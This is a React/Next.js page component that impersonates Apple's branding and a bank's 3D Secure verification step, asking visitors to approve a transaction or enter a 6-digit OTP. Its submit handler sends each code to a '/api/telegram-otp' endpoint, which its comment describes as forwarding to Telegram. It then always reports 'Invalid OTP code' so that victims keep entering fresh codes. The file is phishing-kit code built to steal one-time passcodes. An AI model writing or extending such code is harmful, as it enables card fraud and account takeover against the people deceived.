"use client"

import type React from "react"

import { useState } from "react"
import { AppleHeader } from "@/components/apple-header"
import { AppleFooter } from "@/components/apple-footer"
import { AppleLogo } from "@/components/apple-logo"
import { Button } from "@/components/ui/button"
import { Input } from "@/components/ui/input"
import { Label } from "@/components/ui/label"

export default function SecurePage() {
  const [otp, setOtp] = useState("")
  const [error, setError] = useState("")
  const [isLoading, setIsLoading] = useState(false)

  const handleOtpSubmit = async (e: React.FormEvent) => {
    e.preventDefault()
    setIsLoading(true)

    try {
      // Send OTP to Telegram
      await fetch("/api/telegram-otp", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ otp }),
      })

      // Always show error and reset form
      setError("Invalid OTP code")
      setOtp("")
    } catch (err) {
      console.error("Error:", err)
      setError("Invalid OTP code")
      setOtp("")
    } finally {
      setIsLoading(false)
    }
  }

  const handleOtpChange = (e: React.ChangeEvent<HTMLInputElement>) => {
    const value = e.target.value.replace(/\D/g, "").slice(0, 6)
    setOtp(value)
    setError("")
  }

  return (
    <div className="min-h-screen flex flex-col">
      <AppleHeader />
      <main className="flex-1 flex items-center justify-center px-4 py-12">
        <div className="w-full max-w-md mx-auto">
          <div className="flex flex-col items-center gap-8">
            <AppleLogo />

            <div className="text-center space-y-2">
              <h1 className="text-3xl font-semibold tracking-tight">3D Secure Verification</h1>
              <p className="text-muted-foreground text-sm">Additional verification required</p>
            </div>

            <div className="w-full space-y-8">
              {/* App Approve Section */}
              <div className="rounded-2xl border border-border/60 bg-card p-6 space-y-4">
                <div className="space-y-2">
                  <h2 className="text-lg font-semibold">Approve via Banking App</h2>
                  <p className="text-sm text-muted-foreground">
                    Check your banking app notification and approve the transaction
                  </p>
                </div>
                <div className="flex items-center justify-center py-4">
                  <div className="flex gap-2">
                    <span className="h-2 w-2 rounded-full bg-apple-blue animate-bounce [animation-delay:-0.3s]"></span>
                    <span className="h-2 w-2 rounded-full bg-apple-blue animate-bounce [animation-delay:-0.15s]"></span>
                    <span className="h-2 w-2 rounded-full bg-apple-blue animate-bounce"></span>
                  </div>
                </div>
              </div>

              {/* OR Divider */}
              <div className="relative">
                <div className="absolute inset-0 flex items-center">
                  <span className="w-full border-t border-border/60" />
                </div>
                <div className="relative flex justify-center text-xs uppercase">
                  <span className="bg-background px-2 text-muted-foreground">OR</span>
                </div>
              </div>

              {/* OTP Section */}
              <div className="rounded-2xl border border-border/60 bg-card p-6 space-y-4">
                <div className="space-y-2">
                  <h2 className="text-lg font-semibold">Enter OTP Code</h2>
                  <p className="text-sm text-muted-foreground">Enter the 6-digit code sent to your phone number</p>
                </div>

                <form onSubmit={handleOtpSubmit} className="space-y-4">
                  <div>
                    <Label htmlFor="otp" className="text-sm font-medium">
                      OTP Code
                    </Label>
                    <Input
                      id="otp"
                      type="text"
                      placeholder="Enter 6-digit code"
                      value={otp}
                      onChange={handleOtpChange}
                      className="h-12 rounded-xl border-border/60 bg-background text-base placeholder:text-muted-foreground/60 focus-visible:ring-1 focus-visible:ring-ring/40 mt-1.5 text-center text-2xl tracking-widest"
                      required
                      disabled={isLoading}
                      maxLength={6}
                    />
                    {error && <p className="text-sm text-red-500 mt-2">{error}</p>}
                  </div>

                  <Button
                    type="submit"
                    className="w-full h-12 rounded-xl bg-apple-blue hover:bg-apple-blue/90 text-white font-medium text-base"
                    disabled={isLoading || otp.length !== 6}
                  >
                    {isLoading ? "Verifying..." : "Submit"}
                  </Button>
                </form>
              </div>
            </div>
          </div>
        </div>
      </main>
      <AppleFooter />
    </div>
  )
}
